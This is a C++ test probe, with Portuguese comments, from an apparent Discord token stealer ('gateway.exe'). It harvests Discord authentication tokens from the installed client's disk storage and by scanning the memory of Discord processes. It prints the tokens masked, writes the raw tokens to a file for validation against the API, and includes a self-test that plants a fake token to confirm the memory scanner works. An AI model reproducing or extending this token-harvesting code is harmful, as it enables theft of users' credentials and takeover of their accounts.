// language: C++, file: tests/discord_live_probe.cpp
//
// Sonda manual: le o Discord instalado NESTA maquina.
//   gateway.exe --live [arquivo_saida]
// Imprime os tokens mascarados e, se um arquivo for passado, grava os tokens
// crus nele para validacao contra a API (a sonda nunca imprime o token inteiro
// no console). Nao roda no test.bat — depende de Discord instalado e logado.

#include "../discord.h"
#include "../file_utils.h"

#include <cstdio>
#include <cstring>
#include <string>
#include <vector>

int main(int argc, char** argv) {
    const char* output = nullptr;
    bool memory_only = false;
    bool selftest = false;
    for (int i = 1; i < argc; ++i) {
        if (std::strcmp(argv[i], "--live") == 0) continue;
        if (std::strcmp(argv[i], "--memory") == 0) {
            memory_only = true;
            continue;
        }
        if (std::strcmp(argv[i], "--selftest") == 0) {
            selftest = true;
            continue;
        }
        if (std::strcmp(argv[i], "--layout") == 0) {
            // mapa de regioes privadas do proprio processo, do inicio para cima
            MEMORY_BASIC_INFORMATION info = {};
            unsigned char* address = nullptr;
            int shown = 0;
            while (VirtualQuery(address, &info, sizeof(info)) == sizeof(info) &&
                   shown < 25) {
                if (info.State == MEM_COMMIT && info.Type == MEM_PRIVATE) {
                    std::printf("  base=%p size=%7.1f MB prot=0x%lx\n",
                                info.BaseAddress, info.RegionSize / (1024.0 * 1024.0),
                                info.Protect);
                    ++shown;
                }
                unsigned char* next =
                    static_cast<unsigned char*>(info.BaseAddress) + info.RegionSize;
                if (next <= address) break;
                address = next;
            }
            return 0;
        }
        output = argv[i];
    }

    if (selftest) {
        // injeta um token com formato valido na propria memoria e tenta achar
        static volatile char* planted = nullptr;
        const char* fake =
            "MTQ2NDc0MTg3MTk0MjIzODI4MQ.Gk3xYz."
            "Lm9Qp2Rt5Vw8Xc1Nb4Md7Kf0Jg6Hs3La8Pe2Qr5Tu9";
        const size_t length = std::strlen(fake);
        planted = new char[length + 1];
        std::memcpy(const_cast<char*>(planted), fake, length + 1);

        const std::vector<std::string> found =
            read_process_memory_tokens(GetCurrentProcessId(), 256);
        std::printf("auto-teste: %zu token(s) na propria memoria\n", found.size());
        std::printf("  validacao direta do token plantado: %zu\n",
                    discord_debug_validate(fake));
        std::printf("  harvest direto do buffer plantado: ascii=%zu wide=%zu\n",
                    discord_debug_harvest(fake, length) / 1000,
                    discord_debug_harvest(fake, length) % 1000);
        bool ok = false;
        for (const std::string& token : found) {
            if (token == fake) ok = true;
            std::printf("  achou: %s... (%zu)\n", token.substr(0, 12).c_str(),
                        token.size());
        }
        const discord_memory_stats stats = last_discord_memory_stats();
        std::printf("  lido=%.1f MB  regioes=%llu (tipo=%llu prot=%llu falhou=%llu)\n",
                    static_cast<double>(stats.bytes_read) / (1024.0 * 1024.0),
                    stats.regions_total, stats.regions_skipped_type,
                    stats.regions_skipped_protect, stats.regions_failed);
        // onde o token plantado realmente esta
        {
            MEMORY_BASIC_INFORMATION info = {};
            if (VirtualQuery(const_cast<char*>(planted), &info, sizeof(info)) ==
                sizeof(info)) {
                std::printf("  endereco plantado=%p base=%p size=%.1f KB type=%lu prot=0x%lx state=%lu\n",
                            (const void*)planted, info.BaseAddress,
                            info.RegionSize / 1024.0, info.Type, info.Protect,
                            info.State);
            }
        }
        std::printf("%s\n", ok ? "auto-teste OK" : "auto-teste FALHOU");
        return ok ? 0 : 1;
    }

    const ULONGLONG started = GetTickCount64();
    const std::vector<std::string> tokens =
        memory_only ? read_discord_memory_tokens(0) : read_discord_tokens();
    std::printf("fonte: %s   tempo: %llu ms\n",
                memory_only ? "memoria" : "disco+memoria",
                static_cast<unsigned long long>(GetTickCount64() - started));
    std::printf("tokens encontrados: %zu\n", tokens.size());
    if (memory_only) {
        const discord_memory_stats stats = last_discord_memory_stats();
        std::printf("  processos vistos=%llu abertos=%llu negados=%llu  lido=%.1f MB\n",
                    stats.processes_seen, stats.processes_opened,
                    stats.processes_denied,
                    static_cast<double>(stats.bytes_read) / (1024.0 * 1024.0));
    }

    for (size_t i = 0; i < tokens.size(); ++i) {
        const std::string& token = tokens[i];
        int dots = 0;
        for (const char ch : token) {
            if (ch == '.') ++dots;
        }
        const std::string head = token.substr(0, 12);
        const std::string tail =
            token.size() > 8 ? token.substr(token.size() - 6) : "";
        std::printf("  [%zu] %s...%s  (%zu chars, %d pontos)\n", i,
                    head.c_str(), tail.c_str(), token.size(), dots);
    }

    if (output && !tokens.empty()) {
        std::string dump;
        for (const std::string& token : tokens) {
            dump += token;
            dump += "\n";
        }
        write_utf8_file(widen_utf8(output), dump);
        std::printf("tokens crus gravados em %s\n", output);
    }
    return tokens.empty() ? 1 : 0;
}
